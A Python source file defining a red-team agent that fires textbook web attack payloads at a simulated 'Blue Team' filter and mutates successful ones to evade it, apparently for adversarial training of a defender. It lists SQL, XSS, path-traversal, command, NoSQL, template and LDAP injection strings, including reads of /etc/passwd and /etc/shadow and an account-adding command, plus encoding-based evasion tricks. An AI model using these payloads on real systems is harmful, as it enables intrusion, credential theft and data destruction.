# red_team.py
# The Red Team is the Generator side of our GAN.
# Its job is to generate attack payloads and try to bypass the Blue Team.
# It gets smarter by remembering which attacks worked (bypass = reward).

import random

class RedTeamAgent:
    
    def __init__(self):
        # A library of known, real-world attack payloads sorted by type.
        # These are the "textbook" attacks — the starting point.
        self.attack_library = {
            
            "sql_injection": [
                "' OR '1'='1",
                "' OR 1=1--",
                "admin'--",
                "' UNION SELECT username,password FROM users--",
                "'; DROP TABLE users;--",
                "1; SELECT * FROM information_schema.tables--",
                "' AND SLEEP(5)--",
                "' GROUP BY columnnames having 1=1--",
                "' AND 1=2 UNION SELECT 1,table_name FROM information_schema.tables--",
            ],
            
            "xss": [
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert(1)>",
                "javascript:alert(document.cookie)",
                "<svg onload=alert(1)>",
                "<body onload=alert('XSS')>",
                "\"><script>alert(1)</script>",
                "<input type=text onfocus=alert(1) autofocus>",
            ],
            
            "path_traversal": [
                "../../../../etc/passwd",
                "../../../etc/shadow",
                "..\\..\\..\\windows\\system32\\config\\sam",
                "....//....//etc/passwd",
                "/etc/passwd",
                "/proc/self/environ",
            ],
            
            "command_injection": [
                "; ls -la",
                "| cat /etc/passwd",
                "&& whoami",
                "`id`",
                "$(cat /etc/passwd)",
                "; uname -a",
                "| net user hacker /add",
            ],
            
            "nosql_injection": [
                '{"$gt": ""}',
                '{"$ne": null}',
                '{"$where": "this.password.length > 0"}',
                '{"$regex": ".*"}',
                'admin" || "1"=="1',
            ],
            
            "template_injection": [
                "{{7*7}}",
                "${7*7}",
                "<%= 7*7 %>",
                "{{config.items()}}",
                "{{self.__dict__}}",
                "{{''.__class__.__mro__[2].__subclasses__()}}",
            ],
            
            "ldap_injection": [
                "*)(|(&))",
                "(&(user=*)(password=*))",
                "*)(&(user=admin))",
                "*)(|(password=*))",
            ]
        }
        
        # bypass_memory stores payloads that successfully bypassed the Blue Team.
        # These are used as the base for mutation — like evolving a virus.
        self.bypass_memory = []
        
        # reward_scores tracks how successful each payload has been.
        # Higher score = used more often in future attacks.
        self.reward_scores = {}
        
        # Track stats for the dashboard
        self.total_attacks_fired = 0
        self.total_bypasses = 0

    def generate_attack(self):
        """
        Decide how to generate the next attack.
        
        Strategy:
        - If we have bypass history AND random chance says so, MUTATE a known bypass.
          This is the RL (Reinforcement Learning) part — exploit what worked before.
        - Otherwise, fire a random template attack.
          This is the exploration part — try new things.
        """
        self.total_attacks_fired += 1
        
        # 40% chance to mutate a known bypass if we have any
        if self.bypass_memory and random.random() < 0.4:
            return self._generate_mutation()
        else:
            return self._generate_template()

    def _generate_template(self):
        """Pick a random category and a random payload from that category."""
        category = random.choice(list(self.attack_library.keys()))
        payload = random.choice(self.attack_library[category])
        
        return {
            "payload": payload,
            "category": category,
            "strategy": "template"
        }

    def _generate_mutation(self):
        """
        Take a payload that previously bypassed the Blue Team and mutate it.
        
        This is the key RL part: we know this payload WORKED before.
        Now we transform it slightly to try to bypass the IMPROVED Blue Team.
        Each mutation technique represents a real-world evasion tactic.
        """
        # Pick a previously successful payload
        base_payload = random.choice(self.bypass_memory)
        
        # Pick a random mutation to apply
        mutation_choice = random.randint(1, 10)
        
        if mutation_choice == 1:
            # MUTATION 1: UPPERCASE conversion
            # "select * from users" → "SELECT * FROM USERS"
            # Bypasses case-sensitive keyword filters
            mutated = base_payload.upper()
            mutation_name = "uppercase"
            
        elif mutation_choice == 2:
            # MUTATION 2: Replace spaces with SQL comments /**/
            # "SELECT * FROM users" → "SELECT/**/*/**/FROM/**/users"
            # Many filters block "SELECT " but not "SELECT/**/"
            mutated = base_payload.replace(' ', '/**/')
            mutation_name = "sql_comment_space"
            
        elif mutation_choice == 3:
            # MUTATION 3: URL encode dangerous characters
            # "<script>" → "%3Cscript%3E"
            # Bypasses filters that look for literal < and > characters
            result = ''
            for char in base_payload:
                if char in "'\"<>;=":
                    result += f'%{ord(char):02x}'
                else:
                    result += char
            mutated = result
            mutation_name = "url_encode"
            
        elif mutation_choice == 4:
            # MUTATION 4: Double URL encoding
            # "%" → "%25" so "%27" (single quote) becomes "%2527"
            # Bypasses filters that decode once but not twice
            mutated = base_payload.replace('%', '%25')
            mutation_name = "double_encode"
            
        elif mutation_choice == 5:
            # MUTATION 5: Mixed case (randomise each character's case)
            # "script" → "ScRiPt"
            # Bypasses case-insensitive simple string matching
            mutated = ''.join(
                c.upper() if random.random() > 0.5 else c.lower()
                for c in base_payload
            )
            mutation_name = "mixed_case"
            
        elif mutation_choice == 6:
            # MUTATION 6: Append a SQL comment terminator
            # Adds -- or # at the end to comment out the rest of the SQL query
            mutated = base_payload + random.choice([' --', '#', '/*', ';--'])
            mutation_name = "comment_append"

        elif mutation_choice == 7:
            # MUTATION 7: Hex encoding
            # "admin" → "0x61646d696e"
            # Bypasses literal string filters
            try:
                hex_payload = "".join([f"{ord(c):02x}" for c in base_payload])
                mutated = f"0x{hex_payload}"
            except:
                mutated = base_payload
            mutation_name = "hex_encode"

        elif mutation_choice == 8:
            # MUTATION 8: Base64 encoding (simulated)
            # Bypasses filters that don't decode base64
            import base64
            try:
                mutated = base64.b64encode(base_payload.encode()).decode()
            except:
                mutated = base_payload
            mutation_name = "base64_encode"

        elif mutation_choice == 9:
            # MUTATION 9: Null byte injection
            # Bypasses filters that stop processing at null byte
            mutated = base_payload + "%00"
            mutation_name = "null_byte"

        else:
            # MUTATION 10: Extra whitespace randomization
            # Replaces single space with multiple random whitespaces
            mutated = base_payload.replace(' ', ' ' * random.randint(2, 5))
            mutation_name = "whitespace_expand"
        
        return {
            "payload": mutated,
            "category": self._detect_category(mutated),
            "strategy": f"mutation_{mutation_name}",
            "original": base_payload
        }

    def record_bypass(self, payload):
        """
        Called when this payload successfully bypassed the Blue Team.
        
        We:
        1. Store it in bypass memory (so future mutations can use it)
        2. Increase its reward score (positive reinforcement)
        3. Track the statistic
        """
        if payload not in self.bypass_memory:
            self.bypass_memory.append(payload)
        
        # Increase reward — more successful = more likely to be chosen for mutation
        self.reward_scores[payload] = self.reward_scores.get(payload, 0) + 1
        self.total_bypasses += 1

    def record_blocked(self, payload):
        """
        Called when a payload was caught by the Blue Team.
        Slightly reduces reward score (negative reinforcement).
        """
        if payload in self.reward_scores:
            self.reward_scores[payload] = max(0, self.reward_scores[payload] - 0.5)

    def _detect_category(self, payload):
        """Guess the attack category from the payload content."""
        p = str(payload).lower()
        if any(k in p for k in ['select', 'union', 'drop', 'insert', 'delete', 'sleep', 'where']):
            return "sql_injection"
        if any(k in p for k in ['script', 'onerror', 'onload', 'javascript', 'alert']):
            return "xss"
        if '../' in p or '..\\' in p or 'etc/passwd' in p:
            return "path_traversal"
        if any(k in p for k in ['$', '{{', '{%', '<%=']):
            return "template_injection"
        if any(k in p for k in ['$gt', '$ne', '$where', '$regex']):
            return "nosql_injection"
        if any(k in p for k in ['*)(', '(&', '(|']):
            return "ldap_injection"
        return "command_injection"

    def get_stats(self):
        """Return current stats for the dashboard."""
        return {
            "total_fired": self.total_attacks_fired,
            "total_bypasses": self.total_bypasses,
            "bypass_memory_size": len(self.bypass_memory),
            "top_rewards": sorted(
                self.reward_scores.items(),
                key=lambda x: x[1],
                reverse=True
            )[:3]
        }